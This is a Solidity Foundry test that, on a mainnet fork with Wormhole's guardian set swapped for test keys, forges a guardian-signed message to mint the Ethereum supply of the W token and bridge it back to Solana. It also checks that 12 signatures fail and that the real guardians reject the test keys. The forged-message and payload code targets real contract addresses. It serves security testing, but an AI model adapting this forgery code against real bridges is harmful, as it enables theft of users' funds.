// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
/// Forged guardian signatures mint W on Ethereum; the minted W is then sent home to Solana as an ordinary transfer.
/// Only Wormhole's guardian set 8 is replaced, by 19 test keys. Every contract runs its real code, at block 26,700,000.
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function store(address, bytes32, bytes32) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function warp(uint256) external; function deal(address, uint256) external; function recordLogs() external; struct Log { bytes32[] topics; bytes data; address emitter; } function getRecordedLogs() external returns (Log[] memory); }
interface ITok { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); function approve(address, uint256) external returns (bool); }
interface IMan { function completeInboundQueuedTransfer(bytes32) external; function completeOutboundQueuedTransfer(uint64) external payable returns (uint64); function cancelOutboundQueuedTransfer(uint64) external; function transfer(uint256, uint16, bytes32, bytes32, bool, bytes calldata) external payable returns (uint64); function quoteDeliveryPrice(uint16, bytes calldata) external view returns (uint256[] memory, uint256); function getCurrentInboundCapacity(uint16) external view returns (uint256); function getCurrentOutboundCapacity() external view returns (uint256); struct Peer { bytes32 a; uint8 d; } function getPeer(uint16) external view returns (Peer memory); }
interface ITrx { function receiveMessage(bytes calldata) external; function getWormholePeer(uint16) external view returns (bytes32); }
contract HomeW {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_bytes32(string k, bytes32 v);
    address constant CORE = 0x98f3c9e6E3fAce36bAAd05FE09d375Ef1464288B; ITok constant W = ITok(0xB0fFa8000886e57F86dd5264b9582b2Ad87b2b91);
    IMan constant MAN = IMan(0xc072B1AEf336eDde59A049699Ef4e8Fa9D594A48); ITrx constant TRX = ITrx(0xDb55492d7190D1baE8ACbE03911C4E3E7426870c);
    bytes constant MANUAL = hex"01000101"; uint64 constant AMOUNT = 1066113714350372; // W with 6 decimals: the supply on Ethereum
    receive() external payable {}
    function vaa(uint256 n, bytes memory payload) internal returns (bytes memory) {
        bytes memory body = abi.encodePacked(uint32(1), uint32(7), uint16(1), TRX.getWormholePeer(1), uint64(987654321), uint8(1), payload); bytes32 h = keccak256(abi.encodePacked(keccak256(body))); bytes memory sigs;
        for (uint256 i; i < n; i++) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(1000 + i, h); sigs = abi.encodePacked(sigs, uint8(i), r, s, v - 27); }
        return abi.encodePacked(uint8(1), uint32(8), uint8(n), sigs, body);
    }
    function forged() internal view returns (bytes memory payload, bytes32 digest) {
        bytes memory ntt = abi.encodePacked(hex"994E5454", uint8(6), AMOUNT, bytes32(uint256(1)), bytes32(uint256(uint160(address(this)))), uint16(2));
        bytes memory m = abi.encodePacked(bytes32(uint256(77)), bytes32(uint256(66)), uint16(ntt.length), ntt); digest = keccak256(abi.encodePacked(uint16(1), m));
        payload = abi.encodePacked(hex"9945FF10", MAN.getPeer(1).a, bytes32(uint256(uint160(address(MAN)))), uint16(m.length), m, uint16(0));
    }
    function fork(bool test) internal {
        vm.createSelectFork(vm.envString("RPC"), 26700000); if (!test) return; bytes32 base = keccak256(abi.encode(uint256(8), uint256(2)));
        for (uint256 i; i < 19; i++) vm.store(CORE, bytes32(uint256(keccak256(abi.encode(base))) + i), bytes32(uint256(uint160(vm.addr(1000 + i)))));
    }
    function test_forged_mint_goes_home() public {
        fork(true); uint256 t0 = block.timestamp; uint256 s0 = W.totalSupply(); (bytes memory p, bytes32 d) = forged();
        emit log_named_uint("inbound limit left, W", MAN.getCurrentInboundCapacity(1) / 1e18); emit log_named_uint("outbound limit left, W", MAN.getCurrentOutboundCapacity() / 1e18);
        TRX.receiveMessage(vaa(13, p)); emit log_named_uint("W held right after the forged message", W.balanceOf(address(this)) / 1e18);
        vm.warp(t0 + 1 days + 1); MAN.completeInboundQueuedTransfer(d); uint256 got = W.balanceOf(address(this)); emit log_named_uint("W minted a day later", got / 1e18); require(got == uint256(AMOUNT) * 1e12, "mint"); require(W.totalSupply() == s0 + got);
        (, uint256 fee) = MAN.quoteDeliveryPrice(1, MANUAL); vm.deal(address(this), 1 ether); W.approve(address(MAN), got);
        uint64 seq = MAN.transfer(got, 1, bytes32(uint256(0xA77AC)), bytes32(uint256(0xA77AC)), true, MANUAL); emit log_named_uint("queued transfer number", seq);
        (bool c,) = address(0xBEEF).call(""); c; Stranger z = new Stranger(); require(!z.cancel(MAN, seq), "a stranger cancelled");
        vm.warp(t0 + 2 days + 2); vm.recordLogs(); MAN.completeOutboundQueuedTransfer{value: fee}(seq); Vm.Log[] memory L = vm.getRecordedLogs(); uint256 n;
        for (uint256 i; i < L.length; i++) if (L[i].emitter == CORE && L[i].topics[0] == keccak256("LogMessagePublished(address,uint64,uint32,bytes,uint8)") && address(uint160(uint256(L[i].topics[1]))) == address(TRX)) n++;
        require(n == 1, "no message home"); require(W.balanceOf(address(this)) == 0 && W.totalSupply() == s0); emit log_named_uint("messages published to Solana by the transceiver", n); emit log_named_uint("W left here", W.balanceOf(address(this)));
    }
    function test_twelve_signatures_fail() public { fork(true); (bytes memory p,) = forged(); bytes memory v = vaa(12, p); (bool ok,) = address(TRX).call(abi.encodeWithSelector(ITrx.receiveMessage.selector, v)); require(!ok); }
    function test_real_guardians_refuse_test_keys() public { fork(false); (bytes memory p,) = forged(); bytes memory v = vaa(13, p); (bool ok,) = address(TRX).call(abi.encodeWithSelector(ITrx.receiveMessage.selector, v)); require(!ok); }
}
contract Stranger { function cancel(IMan m, uint64 s) external returns (bool ok) { (ok,) = address(m).call(abi.encodeWithSelector(IMan.cancelOutboundQueuedTransfer.selector, s)); } }
